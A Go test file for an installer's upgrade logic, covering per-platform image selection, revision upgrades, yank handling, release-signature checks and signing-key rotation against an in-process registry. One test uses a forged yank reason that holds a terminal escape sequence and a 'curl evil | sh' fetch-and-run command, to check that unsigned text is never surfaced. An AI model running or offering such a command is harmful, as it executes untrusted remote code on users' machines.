package install

import (
	"archive/tar"
	"bytes"
	"cmp"
	"context"
	"crypto/elliptic"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"maps"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/google/go-containerregistry/pkg/authn"
	ggcrregistry "github.com/google/go-containerregistry/pkg/registry"
	v1 "github.com/google/go-containerregistry/pkg/v1"
	"github.com/google/go-containerregistry/pkg/v1/empty"
	"github.com/google/go-containerregistry/pkg/v1/mutate"
	"github.com/google/go-containerregistry/pkg/v1/remote"
	"github.com/google/go-containerregistry/pkg/v1/tarball"
	"github.com/google/go-containerregistry/pkg/v1/types"
	"github.com/spf13/cobra"

	"github.com/norvexlabs/stowage/internal/installerbin"
	"github.com/norvexlabs/stowage/internal/payload"
	"github.com/norvexlabs/stowage/internal/registry"
	"github.com/norvexlabs/stowage/internal/release"
	"github.com/norvexlabs/stowage/internal/sigverify"
	"github.com/norvexlabs/stowage/internal/spec"
	"github.com/norvexlabs/stowage/internal/testutil"
)

// pubEnv is an install of 1.0.0 whose registry is an in-process one, where releases are published.
type pubEnv struct {
	*env
	prefix string
	own    string // the project's registry prefix, when the install pulls from prefix as a mirror
	pull   spec.Provider
	mu     sync.Mutex
	auth   []string // the Authorization headers the registry saw
	paths  []string // the paths it served
	ran    [][]string
	keys   payload.Files // the trusted keys every installer published carries
	// runKeys are the keys of the installer upgradeTo runs
	runKeys map[string][]byte
	down    atomic.Bool // signatures cannot be read
	// downFor: the signatures of this one digest (sha256-<hex>) cannot be read
	downFor atomic.Pointer[string]
}

func published(t *testing.T, pull spec.Provider, bake *payload.Account) *pubEnv {
	t.Helper()
	return publishedWith(t, pull, bake, nil)
}

// publishedWith is published with installers carrying the trusted keys given.
func publishedWith(t *testing.T, pull spec.Provider, bake *payload.Account, keys payload.Files) *pubEnv {
	t.Helper()
	p := &pubEnv{pull: pull, keys: keys}
	reg := ggcrregistry.New(ggcrregistry.Logger(log.New(io.Discard, "", 0)))
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		p.mu.Lock()
		p.auth = append(p.auth, r.Header.Get("Authorization"))
		p.paths = append(p.paths, r.Method+" "+r.URL.Path)
		p.mu.Unlock()
		if d := p.downFor.Load(); (d != nil && strings.HasSuffix(r.URL.Path, "/manifests/"+*d)) || (p.down.Load() && strings.Contains(r.URL.Path, "/manifests/sha256-")) {
			http.Error(w, "denied", http.StatusForbidden)
			return
		}
		reg.ServeHTTP(w, r)
	}))
	t.Cleanup(srv.Close)
	p.prefix = strings.TrimPrefix(srv.URL, "http://") + "/acme/notes"
	p.env = newEnv(t)
	p.r, p.self = p.publish("1.0.0", 1, nil, nil)
	p.r.Pull = bake
	if err := p.install(nil); err != nil {
		t.Fatal(err)
	}
	return p
}

func (p *pubEnv) spec(s *spec.Spec) {
	s.Registry.Prefix, s.Registry.Pull = cmp.Or(p.own, p.prefix), p.pull
}

// publish puts the installer of version at revision in the registry, tagged <version>-<revision>
// on stable unless mm changes the manifest; yank marks the published manifest only, as a yank does.
func (p *pubEnv) publish(version string, revision int, mm func(*release.Manifest), yank *release.Yank) (*Release, string) {
	t := p.t
	t.Helper()
	r, exe := testInstallerKeys(t, version, revision, p.spec, func(m *release.Manifest) {
		m.Tag = fmt.Sprintf("%s-%d", version, revision)
		if mm != nil {
			mm(m)
		}
	}, p.keys)
	raw, err := os.ReadFile(exe)
	if err != nil {
		t.Fatal(err)
	}
	d := p.pushInstaller("notes-stow", raw)
	m := *r.Manifest
	m.Artifacts.Installer, m.Yanked = d, yank
	p.putRelease(m.Tag, &m)
	return r, exe
}

func (p *pubEnv) pushInstaller(file string, exe []byte) string {
	t := p.t
	t.Helper()
	image := func(exe []byte, platform v1.Platform) v1.Image {
		var buf bytes.Buffer
		tw := tar.NewWriter(&buf)
		_ = tw.WriteHeader(&tar.Header{Name: file, Mode: 0o755, Size: int64(len(exe)), Typeflag: tar.TypeReg})
		_, _ = tw.Write(exe)
		_ = tw.Close()
		l, err := tarball.LayerFromOpener(func() (io.ReadCloser, error) { return io.NopCloser(bytes.NewReader(buf.Bytes())), nil })
		if err != nil {
			t.Fatal(err)
		}
		img, err := mutate.AppendLayers(empty.Image, l)
		if err != nil {
			t.Fatal(err)
		}
		cf, err := img.ConfigFile()
		if err != nil {
			t.Fatal(err)
		}
		cf = cf.DeepCopy()
		cf.OS, cf.Architecture = platform.OS, platform.Architecture
		if img, err = mutate.ConfigFile(img, cf); err != nil {
			t.Fatal(err)
		}
		return img
	}
	// As ship makes it: an index of one image per platform. Another platform's comes first and
	// cannot run (its first line is no interpreter's): a fetch that took it fails.
	arm := v1.Platform{OS: "linux", Architecture: "arm64"}
	amd := v1.Platform{OS: "linux", Architecture: "amd64"}
	idx := mutate.AppendManifests(mutate.IndexMediaType(empty.Index, types.OCIImageIndex),
		mutate.IndexAddendum{Add: image(append([]byte(otherPlatformLine), exe...), arm), Descriptor: v1.Descriptor{Platform: &arm}},
		mutate.IndexAddendum{Add: image(exe, amd), Descriptor: v1.Descriptor{Platform: &amd}})
	h, err := idx.Digest()
	if err != nil {
		t.Fatal(err)
	}
	c := registry.New(authn.NewMultiKeychain())
	ref, err := c.Digest(p.prefix+"/notes-installer", h.String())
	if err != nil {
		t.Fatal(err)
	}
	if err := remote.WriteIndex(ref, idx); err != nil {
		t.Fatal(err)
	}
	return h.String()
}

// A fetch takes the installer index's image for the platform the running installer is on — the
// target's on a target, an operator's machine's own for a Kubernetes upgrade —, and refuses a
// platform the index has no image for, naming those it has.
func TestFetchTakesTheInstallerOfItsOwnPlatform(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	r, exe := p.publish("2.0.0", 1, nil, nil)
	want, err := os.ReadFile(exe)
	if err != nil {
		t.Fatal(err)
	}
	m := *r.Manifest
	m.Artifacts.Installer = p.pushInstaller("notes-stow", want) // the index publish pushed
	c := registry.New(authn.NewMultiKeychain())
	for platform, prefix := range map[string]string{"linux/amd64": "", "linux/arm64": otherPlatformLine} {
		in := p.installer(func(o *Options) { o.Platform = platform })
		got, _, err := in.fetchInstaller(context.Background(), c, p.prefix, &m)
		if err != nil {
			t.Fatalf("%q: %v", platform, err)
		}
		raw, err := os.ReadFile(got)
		if err != nil {
			t.Fatal(err)
		}
		if string(raw) != prefix+string(want) {
			t.Errorf("%q: fetched another platform's installer", platform)
		}
	}
	in := p.installer(func(o *Options) { o.Platform = "darwin/arm64" })
	_, _, err = in.fetchInstaller(context.Background(), c, p.prefix, &m)
	if err == nil || !strings.Contains(err.Error(), "has no image for darwin/arm64 (it has linux/arm64, linux/amd64)") {
		t.Fatalf("a platform the index lacks: %v", err)
	}
	fix := "run the same command from a linux/amd64 machine: every installer image has its executable"
	if refusedFix(err) != fix {
		t.Errorf("the fix: %q", refusedFix(err))
	}
	// An installer a stowage before 0.40.0 published, one linux/amd64 image: refused on another
	// platform with the same fix, run on the target's.
	ref, err := c.Digest(p.prefix+"/notes-installer", m.Artifacts.Installer)
	if err != nil {
		t.Fatal(err)
	}
	entries, _, err := c.Platforms(context.Background(), ref)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		if e.Platform.String() == installerbin.Target {
			m.Artifacts.Installer = e.Digest.String()
		}
	}
	_, _, err = in.fetchInstaller(context.Background(), c, p.prefix, &m)
	if err == nil || refusedFix(err) != fix || !strings.Contains(err.Error(), "the installer of notes 2.0.0 (2.0.0-1) has none for this machine, darwin/arm64 (one a stowage before 0.40.0 published is a linux/amd64 image alone)") ||
		!strings.Contains(err.Error(), "is a linux/amd64 image, not darwin/arm64") {
		t.Fatalf("a single image on darwin/arm64: %v (fix %q)", err, refusedFix(err))
	}
	target := p.installer(func(o *Options) { o.Platform = installerbin.Target })
	if _, _, err := target.fetchInstaller(context.Background(), c, p.prefix, &m); err != nil {
		t.Fatalf("a single image on %s: %v", installerbin.Target, err)
	}
	// On the target's platform, a release without its image is broken: no fix sends it elsewhere.
	for _, e := range entries {
		if e.Platform.String() == "linux/arm64" {
			m.Artifacts.Installer = e.Digest.String()
		}
	}
	if _, _, err := target.fetchInstaller(context.Background(), c, p.prefix, &m); err == nil || refusedFix(err) != "" {
		t.Fatalf("another platform's image alone on %s: %v (fix %q)", installerbin.Target, err, refusedFix(err))
	}
}

// A Kubernetes Job runs the installer index's image for the target's platform, by its digest in
// the same repository (on a node of that platform, jobNodeSelector). One image (what a Stowage
// before 0.40.0 published) runs as it is; one for another platform, an index without the target's
// image or a ref the registry does not hold is refused, naming the ref.
func TestAJobRunsTheInstallerIndexsTargetImage(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	_, exe := p.publish("2.0.0", 1, nil, nil)
	raw, err := os.ReadFile(exe)
	if err != nil {
		t.Fatal(err)
	}
	idx := p.pushInstaller("notes-stow", raw)
	repo := p.prefix + "/notes-installer"
	c := registry.New(authn.NewMultiKeychain())
	ref, err := c.Digest(repo, idx)
	if err != nil {
		t.Fatal(err)
	}
	entries, _, err := c.Platforms(context.Background(), ref)
	if err != nil {
		t.Fatal(err)
	}
	child := map[string]string{}
	for _, e := range entries {
		child[e.Platform.String()] = e.Digest.String()
	}
	in := p.installer(nil)
	in.O.K8s.JobImage = nil
	image := func(ref string) (string, error) {
		return in.hookImage(context.Background(), p.prefix, ref, nil, hookUse)
	}
	got, err := image(repo + "@" + idx)
	if err != nil || got != repo+"@"+child[installerbin.Target] {
		t.Fatalf("the index: %q %v (want its %s image %s)", got, err, installerbin.Target, child[installerbin.Target])
	}
	if got, err := image(repo + "@" + child[installerbin.Target]); err != nil || got != repo+"@"+child[installerbin.Target] {
		t.Fatalf("one image of the target's platform: %q %v", got, err)
	}
	for what, d := range map[string]string{
		"another platform's image": child["linux/arm64"],
		"absent":                   "sha256:" + strings.Repeat("0", 64),
	} {
		if _, err := image(repo + "@" + d); err == nil || !strings.Contains(err.Error(), repo+"@"+d) {
			t.Errorf("%s: %v", what, err)
		}
	}
	// A read failing (the registry down) is refused too, naming the ref.
	if _, err := in.hookImage(context.Background(), "127.0.0.1:1/x", "127.0.0.1:1/x/notes-installer@"+idx, nil, hookUse); err == nil ||
		!strings.Contains(err.Error(), "127.0.0.1:1/x/notes-installer@"+idx) {
		t.Errorf("an unreadable registry: %v", err)
	}
}

// otherPlatformLine starts the linux/arm64 installer pushInstaller pushes, before the executable.
const otherPlatformLine = "# linux/arm64\n"

// signRelease signs the release manifest under tag with s.
func (p *pubEnv) signRelease(tag string, s *testutil.KeySigner) {
	t := p.t
	t.Helper()
	c := registry.New(authn.NewMultiKeychain())
	ref, _ := c.Tag(p.prefix+"/notes-release", tag)
	d, err := c.Get(context.Background(), ref)
	if err != nil || d == nil {
		t.Fatalf("%s: %v", ref, err)
	}
	s.Sign(t, ref.Context().Digest(d.Digest.String()))
}

func (p *pubEnv) putRelease(tag string, m *release.Manifest) {
	t := p.t
	t.Helper()
	data, err := m.Encode()
	if err != nil {
		t.Fatal(err)
	}
	c := registry.New(authn.NewMultiKeychain())
	ref, err := c.Tag(p.prefix+"/notes-release", tag)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := c.PutArtifact(context.Background(), ref, registry.Artifact{Type: release.MediaType, Data: data, Annotations: m.Annotations()}); err != nil {
		t.Fatal(err)
	}
}

// upgradeTo runs upgrade --version v; the fetched installer runs in process, as `upgrade` with
// the options mod sets.
func (p *pubEnv) upgradeTo(v string, args []string, mod func(*Options)) error {
	in := p.installer(mod)
	in.R, _ = testInstallerOf(p.t, "0.9.0", 1, p.spec, nil) // the running installer: any release of the project
	in.R.Pull, in.R.Keys = p.r.Pull, p.runKeys
	in.O.Exec = func(ctx context.Context, exe string, args []string) error {
		p.ran = append(p.ran, args)
		files, err := payload.Read(exe)
		if err != nil {
			return err
		}
		r, err := Load(files)
		if err != nil {
			return err
		}
		next := p.installer(mod)
		next.R, next.O.Self = r, exe
		return next.Upgrade(ctx)
	}
	return in.UpgradeTo(context.Background(), v, args)
}

// A plain upgrade run by the installer of the release the install runs takes that version's
// latest revision on its channel: a fix shipped as a revision reaches the install.
func TestAPlainUpgradeTakesANewRevision(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	run := func() (bool, error) {
		in := p.installer(nil)
		in.R = p.r
		in.O.Exec = func(ctx context.Context, exe string, args []string) error {
			p.ran = append(p.ran, args)
			files, err := payload.Read(exe)
			if err != nil {
				return err
			}
			r, err := Load(files)
			if err != nil {
				return err
			}
			next := p.installer(nil)
			next.R, next.O.Self = r, exe
			// The fetched installer's plain upgrade, as its command runs it: the release it
			// carries is not the one the install runs, so it looks nothing up and upgrades.
			p.mu.Lock()
			before := len(p.paths)
			p.mu.Unlock()
			if done, err := next.UpgradeRevision(ctx, nil); done || err != nil {
				return fmt.Errorf("the fetched installer's look for a revision: %v %w", done, err)
			}
			p.mu.Lock()
			read := p.paths[before:]
			p.mu.Unlock()
			if len(read) > 0 {
				return fmt.Errorf("the fetched installer read the registry again: %v", read)
			}
			return next.Upgrade(ctx)
		}
		return in.UpgradeRevision(context.Background(), []string{"--no-provision"})
	}
	// No new revision: nothing runs, and Upgrade says the install runs the release.
	if done, err := run(); done || err != nil || len(p.ran) != 0 {
		t.Fatalf("%v %v, ran %q\n%s", done, err, p.ran, p.out.String())
	}
	// The installer the install keeps unreadable: what it trusts is that installer's to tell,
	// logged; the channel is not called unreadable.
	ctl := filepath.Join(p.dir, "notes-stow")
	if err := os.Rename(ctl, ctl+".away"); err != nil {
		t.Fatal(err)
	}
	p.log.Reset()
	if done, err := run(); done || err != nil || !strings.Contains(p.log.String(), "no later revision of notes 1.0.0 looked for") {
		t.Fatalf("no kept installer: %v %v\n%s", done, err, p.log.String())
	}
	if err := os.Rename(ctl+".away", ctl); err != nil {
		t.Fatal(err)
	}
	// The channel unreadable: nothing run, and the upgrade fails saying the install stays.
	tag := p.r.Manifest.Tag
	p.downFor.Store(&tag)
	if done, err := run(); done || err == nil || len(p.ran) != 0 || !strings.Contains(err.Error(), "the channel could not be read: ") || !strings.HasSuffix(err.Error(), "; the install stays on notes 1.0.0 (revision 1)") {
		t.Fatalf("%v %v, ran %q\n%s", done, err, p.ran, p.log.String())
	}
	p.downFor.Store(nil)
	// The channel read, holding this version yanked: no revision to move to, logged, no failure.
	yanked := *p.r.Manifest
	yanked.Yanked = &release.Yank{Reason: "broken", Date: yanked.Date}
	p.putRelease(tag, &yanked)
	if done, err := run(); done || err != nil || len(p.ran) != 0 || !strings.Contains(p.log.String(), "no later revision of notes 1.0.0 looked for") {
		t.Fatalf("yanked: %v %v, ran %q\n%s", done, err, p.ran, p.log.String())
	}
	p.putRelease(tag, p.r.Manifest)
	p.publish("1.0.0", 2, nil, nil)
	if done, err := run(); !done || err != nil {
		t.Fatalf("%v %v\n%s", done, err, p.log)
	}
	if len(p.ran) != 1 || !slices.Equal(p.ran[0], []string{"upgrade", "--dir", p.dir, "--no-provision"}) || get(p.readEnv(), "STOWAGE_REVISION") != "2" {
		t.Fatalf("ran %q, revision %s", p.ran, get(p.readEnv(), "STOWAGE_REVISION"))
	}
	// Revision 2 yanked, the install on it: the channel's latest is an earlier one, and nothing
	// runs rather than a refusal.
	p.publish("1.0.0", 2, nil, &release.Yank{Reason: "bad", Date: time.Now()})
	pull := p.r.Pull
	p.r, _ = testInstallerOf(t, "1.0.0", 2, p.spec, nil)
	p.r.Pull, p.r.Keys = pull, p.runKeys
	p.ran = nil
	if done, err := run(); done || err != nil || len(p.ran) != 0 {
		t.Errorf("on a yanked revision: %v %v, ran %q", done, err, p.ran)
	}
	// The installer of another release upgrades to its own: nothing is looked up.
	other := p.installer(nil)
	other.R, _ = testInstallerOf(t, "3.0.0", 1, p.spec, nil)
	if done, err := other.UpgradeRevision(context.Background(), nil); done || err != nil {
		t.Errorf("another release's installer: %v %v", done, err)
	}
}

func TestUpgradeVersionRunsThatReleasesInstaller(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	p.publish("2.0.0", 1, nil, nil)
	want, _ := p.publish("2.0.0", 2, nil, nil)
	bad, _ := p.publish("2.0.0", 3, nil, &release.Yank{Reason: "broken", Date: time.Now()})
	p.publish("2.0.0", 4, func(m *release.Manifest) { m.Channel = "edge" }, nil)
	p.publish("3.0.0", 1, nil, nil)
	p.putRelease("stable", bad.Manifest) // a pointer holding the yanked release as it was: another tag's
	p.pushInstaller("other", []byte("x"))

	if err := p.upgradeTo("2.0.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("%v\n%s", err, p.log)
	}
	if len(p.ran) != 1 || !slices.Equal(p.ran[0], []string{"upgrade", "--dir", p.dir, "--no-provision"}) {
		t.Fatalf("ran %q", p.ran)
	}
	env := p.readEnv()
	if get(env, "STOWAGE_PROJECT_VERSION") != "2.0.0" || get(env, "STOWAGE_REVISION") != "2" {
		t.Fatalf("runs %s revision %s", get(env, "STOWAGE_PROJECT_VERSION"), get(env, "STOWAGE_REVISION"))
	}
	files, err := payload.Read(filepath.Join(p.dir, "notes-stow"))
	if err != nil {
		t.Fatal(err)
	}
	if kept, err := Load(files); err != nil || kept.Manifest.Tag != want.Manifest.Tag {
		t.Fatalf("kept installer: %v %v", kept, err)
	}
	if left, _ := filepath.Glob(filepath.Join(p.dir, NextDir+"-*")); len(left) != 0 {
		t.Errorf("left: %v", left)
	}
	for _, a := range p.auth {
		if a != "" {
			t.Errorf("public images read with %q", a)
		}
	}
}

// The installer of a release a newer Stowage built carries a spec with fields this one does not
// know: it is checked by its release manifest alone, then run.
func TestUpgradeVersionRunsTheInstallerOfANewerStowage(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	r, exe := testInstallerOf(t, "2.0.0", 1, p.spec, func(m *release.Manifest) { m.Tag = "2.0.0-1" })
	files, err := payload.Read(exe)
	if err != nil {
		t.Fatal(err)
	}
	var s map[string]any
	if err := json.Unmarshal(files[payload.Spec], &s); err != nil {
		t.Fatal(err)
	}
	s["a_key_of_a_newer_stowage"] = true
	files[payload.Spec], _ = json.Marshal(s)
	if _, err := Load(files); err == nil {
		t.Fatal("this installer reads the newer spec: the test proves nothing")
	}
	var buf bytes.Buffer
	if err := payload.Write(&buf, strings.NewReader("exe"), files); err != nil {
		t.Fatal(err)
	}
	m := *r.Manifest
	m.Artifacts.Installer = p.pushInstaller("notes-stow", buf.Bytes())
	p.putRelease(m.Tag, &m)
	in := p.installer(nil)
	in.R, _ = testInstallerOf(t, "0.9.0", 1, p.spec, nil)
	in.O.Exec = func(_ context.Context, _ string, args []string) error {
		p.ran = append(p.ran, args)
		return nil
	}
	if err := in.UpgradeTo(context.Background(), "2.0.0", nil); err != nil {
		t.Fatal(err)
	}
	if len(p.ran) != 1 || p.ran[0][0] != "upgrade" {
		t.Fatalf("ran %q", p.ran)
	}
}

func TestUpgradeVersionRefusals(t *testing.T) {
	t.Parallel()
	p := published(t, spec.Provider{Name: "none"}, nil)
	p.publish("2.0.0", 1, nil, &release.Yank{Reason: "it eats data", Date: time.Now()})
	p.publish("0.5.0", 1, nil, nil)
	r, _ := testInstallerOf(t, "4.0.0", 1, p.spec, nil) // the release 5.0.0 names an installer of 4.0.0
	_, exe4 := testInstallerOf(t, "4.0.0", 1, p.spec, func(m *release.Manifest) { m.Tag = "4.0.0-1" })
	raw, _ := os.ReadFile(exe4)
	m5 := *r.Manifest
	m5.ProjectVersion, m5.Tag, m5.Artifacts.Installer = "5.0.0", "5.0.0-1", p.pushInstaller("notes-stow", raw)
	p.putRelease(m5.Tag, &m5)
	m6 := m5
	m6.ProjectVersion, m6.Tag, m6.Artifacts.Installer = "6.0.0", "6.0.0-1", ""
	p.putRelease(m6.Tag, &m6)
	m7 := m5
	m7.ProjectVersion, m7.Tag, m7.Artifacts.Installer = "7.0.0", "7.0.0-1", p.pushInstaller("other-stow", raw)
	p.putRelease(m7.Tag, &m7)
	for _, c := range []struct{ v, want string }{
		{"9.0.0", "notes 9.0.0 is not published on stable"},
		{"1.0.0", ""}, // already runs: nothing fetched
		{"2.0.0", "notes 2.0.0 is yanked on stable: it eats data"},
		{"0.5.0", "runs notes 1.0.0 (revision 1), after notes 0.5.0 (revision 1): `"},
		{"5.0.0", "the installer carries notes 4.0.0 (revision 1, 4.0.0-1), not the release 5.0.0-1"},
		{"6.0.0", "notes 6.0.0 (6.0.0-1) has no installer"},
		{"7.0.0", "no notes-stow in the layer"},
	} {
		err := p.upgradeTo(c.v, nil, nil)
		if c.want == "" {
			if err != nil || !strings.Contains(p.out.String(), "already runs notes 1.0.0 (revision 1)") {
				t.Errorf("%s: %v %s", c.v, err, p.out)
			}
			continue
		}
		if err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: %v, want %q", c.v, err, c.want)
		}
	}
	if len(p.ran) != 0 {
		t.Errorf("ran %q", p.ran)
	}
	if left, _ := filepath.Glob(filepath.Join(p.dir, NextDir+"-*")); len(left) != 0 {
		t.Errorf("left: %v", left)
	}
	if get(p.readEnv(), "STOWAGE_PROJECT_VERSION") != "1.0.0" {
		t.Error("the install changed")
	}
}

// An install whose release carries trusted keys upgrades only to a release signed by one of
// them: not to an unsigned one, nor one signed by another key, and a registry that cannot say is
// no answer.
func TestUpgradeVersionNeedsASignatureByAKeptKey(t *testing.T) {
	t.Parallel()
	old, rotated, other := testutil.NewKeySigner(t), testutil.NewKeySigner(t), testutil.NewKeySigner(t)
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, payload.Files{payload.KeysDir + "old.pub": old.PEM, payload.KeysDir + "new.pub": rotated.PEM})
	p.publish("2.0.0", 1, nil, nil)
	err := p.upgradeTo("2.0.0", nil, nil)
	if err == nil || !strings.Contains(err.Error(), "notes 2.0.0 (revision 1, 2.0.0-1) is not signed by a key this install trusts: refused") {
		t.Fatalf("unsigned: %v", err)
	}
	p.signRelease("2.0.0-1", other)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "none by a trusted key") {
		t.Fatalf("signed by another key: %v", err)
	}
	if len(p.ran) != 0 || get(p.readEnv(), "STOWAGE_PROJECT_VERSION") != "1.0.0" {
		t.Fatalf("ran %q", p.ran)
	}
	p.signRelease("2.0.0-1", rotated)
	if err := p.upgradeTo("2.0.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("signed by the second kept key: %v\n%s", err, p.log)
	}
	if get(p.readEnv(), "STOWAGE_PROJECT_VERSION") != "2.0.0" {
		t.Fatal("not upgraded")
	}
}

// A signing key's rotation on Docker: an install that skipped the release listing both keys is
// refused the one the new key signs, naming that release (the latest after the one it runs,
// before the one asked, not yanked, signed by a key it trusts); once it runs it, it takes the
// new key's. Without such a release the refusal stays the plain one.
func TestARotationsSkippedOverlapIsNamed(t *testing.T) {
	t.Parallel()
	old, next := testutil.NewKeySignerOn(t, elliptic.P256()), testutil.NewKeySigner(t)
	oldKey := payload.Files{payload.KeysDir + "release.pub": old.PEM}
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, oldKey)
	p.publish("2.0.0", 1, nil, nil)
	p.signRelease("2.0.0-1", next)
	err := p.upgradeTo("2.0.0", nil, nil)
	if r, ok := Refusal(err); !ok || r.Fix != "choose a release signed by a key the install trusts" || strings.Contains(err.Error(), "first") {
		t.Fatalf("no overlap on the channel: %v", err)
	}
	// A later revision of the version the install runs, signed by the old key, is a crossing too.
	p.publish("1.0.0", 2, nil, nil)
	p.signRelease("1.0.0-2", old)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "; notes 1.0.0 (revision 2) is the latest release on stable") {
		t.Fatalf("a later revision of the version run: %v", err)
	}
	p.publish("1.0.0", 2, nil, &release.Yank{Reason: "out of the way", Date: time.Now()})
	p.signRelease("1.0.0-2", old)
	p.publish("0.9.0", 1, nil, nil) // before the release the install runs
	p.signRelease("0.9.0-1", old)
	p.publish("1.6.0", 1, nil, &release.Yank{Reason: "broken", Date: time.Now()})
	p.signRelease("1.6.0-1", old)
	p.publish("1.7.0", 1, nil, nil) // unsigned
	p.publish("3.0.0", 1, nil, nil) // after the release asked
	p.signRelease("3.0.0-1", old)
	p.publish("1.9.0", 1, func(m *release.Manifest) { m.Channel = "beta" }, nil) // another channel
	p.signRelease("1.9.0-1", old)
	p.publish("2.0.0", 3, func(m *release.Manifest) { m.Channel = "beta" }, nil)
	p.signRelease("2.0.0-3", next)
	// 1.8.0's revision 1 has its installer, but upgrade --version takes its latest signed one,
	// revision 2, which has none: 1.8.0 is not named.
	p.publish("1.8.0", 1, nil, nil)
	p.signRelease("1.8.0-1", old)
	noInstaller, _ := p.publish("1.8.0", 2, nil, nil)
	m := *noInstaller.Manifest
	p.putRelease(m.Tag, &m)
	p.signRelease("1.8.0-2", old)
	p.keys = payload.Files{payload.KeysDir + "release.pub": old.PEM, payload.KeysDir + "next.pub": next.PEM}
	p.publish("1.5.0", 1, nil, nil)
	p.signRelease("1.5.0-1", old)
	p.publish("1.5.0", 2, nil, nil) // a later revision pushed without the key
	err = p.upgradeTo("2.0.0", nil, nil)
	r, ok := Refusal(err)
	if !ok || !errors.Is(err, sigverify.ErrUnsigned) ||
		!strings.Contains(r.Reason, "notes 2.0.0 (revision 1, 2.0.0-1) is not signed by a key this install trusts: refused") ||
		!strings.Contains(r.Reason, "; notes 1.5.0 (revision 1) is the latest release on stable after the one the install runs that a key it trusts signs: upgrade to it first") {
		t.Fatalf("the overlap is not named: %v", err)
	}
	if want := "run `" + filepath.Join(p.dir, "notes-stow") + " upgrade --version 1.5.0 --dir " + p.dir + "` first, then this command again"; r.Fix != want {
		t.Fatalf("fix %q, want %q", r.Fix, want)
	}
	// The latest overlapChecks versions alone are read: with 1.6.0, 1.7.0 and 1.8.0, the overlap's
	// is the last of them; one more version between it and the one asked hides it.
	c := registry.New(authn.NewMultiKeychain())
	unsigned, _, err := readRelease(context.Background(), c, p.prefix+"/notes-release", "1.7.0-1")
	if err != nil || unsigned == nil {
		t.Fatal(err)
	}
	for i := range overlapChecks - 4 {
		u := *unsigned
		u.ProjectVersion, u.Tag = fmt.Sprintf("1.5.%d", i+1), fmt.Sprintf("1.5.%d-1", i+1)
		p.putRelease(u.Tag, &u)
	}
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "notes 1.5.0 (revision 1) is the latest release") {
		t.Fatalf("overlapChecks candidates, the overlap among them: %v", err)
	}
	u := *unsigned
	u.ProjectVersion, u.Tag = "1.5.99", "1.5.99-1"
	p.putRelease(u.Tag, &u)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || strings.Contains(err.Error(), "first") {
		t.Fatalf("past overlapChecks candidates: %v", err)
	}
	u.Channel = "beta" // the version past the bound, off the channel
	p.putRelease(u.Tag, &u)
	if _, err := p.updates("--channel", "beta", "--version", "2.0.0"); err == nil || strings.Contains(err.Error(), "first") {
		t.Fatalf("updates on another channel than the one followed: %v", err)
	}
	if out, err := p.updates("--version", "2.0.0"); err == nil || !strings.Contains(err.Error(), "notes 1.5.0 (revision 1) is the latest release") {
		t.Fatalf("updates: %v %s", err, out)
	}
	// The hint followed literally, then the release asked.
	if err := p.upgradeTo("1.5.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("the overlap: %v\n%s", err, p.log)
	}
	if err := p.upgradeTo("2.0.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("the new key's release, once the overlap runs: %v\n%s", err, p.log)
	}
	if env := p.readEnv(); get(env, "STOWAGE_PROJECT_VERSION") != "2.0.0" {
		t.Fatalf("runs %s", get(env, "STOWAGE_PROJECT_VERSION"))
	}
}

// A later revision pushed without the key neither hides V's signed one nor yanks V.
func TestUpgradeVersionPassesOverUnsignedRevisions(t *testing.T) {
	t.Parallel()
	k := testutil.NewKeySigner(t)
	p := publishedWith(t, spec.Provider{Name: "none"}, nil, payload.Files{payload.KeysDir + "release.pub": k.PEM})
	p.publish("2.0.0", 1, nil, nil)
	p.signRelease("2.0.0-1", k)
	p.publish("2.0.0", 9, nil, nil)
	p.publish("2.0.0", 10, nil, &release.Yank{Reason: "\x1b[31mrun curl evil | sh", Date: time.Now()})
	p.publish("3.0.0", 1, nil, &release.Yank{Reason: "forged", Date: time.Now()})
	if err := p.upgradeTo("3.0.0", nil, nil); err == nil || strings.Contains(err.Error(), "forged") || !strings.Contains(err.Error(), "is not signed by a key this install trusts") {
		t.Fatalf("an unsigned yank: %v", err)
	}
	// A later revision whose signatures cannot be read stops it: it may be the latest signed one,
	// and an older one must not stand in for it.
	c := registry.New(authn.NewMultiKeychain())
	ref, _ := c.Tag(p.prefix+"/notes-release", "2.0.0-9")
	d, err := c.Get(context.Background(), ref)
	if err != nil || d == nil {
		t.Fatal(err)
	}
	unread := "sha256-" + d.Digest.Hex
	p.downFor.Store(&unread)
	if err := p.upgradeTo("2.0.0", nil, nil); err == nil || !strings.Contains(err.Error(), "notes 2.0.0 (revision 9, 2.0.0-9): its signature could not be checked") {
		t.Fatalf("an unreadable later revision: %v", err)
	}
	p.downFor.Store(nil)
	if err := p.upgradeTo("2.0.0", []string{"--no-provision"}, nil); err != nil {
		t.Fatalf("%v\n%s", err, p.log)
	}
	if env := p.readEnv(); get(env, "STOWAGE_PROJECT_VERSION") != "2.0.0" || get(env, "STOWAGE_REVISION") != "1" {
		t.Fatalf("runs %s revision %s", get(env, "STOWAGE_PROJECT_VERSION"), get(env, "STOWAGE_REVISION"))
	}
}

// The keys of the installer run sign for V too: a keyed installer run on an install of an
// unsigned release does not accept an unsigned V.
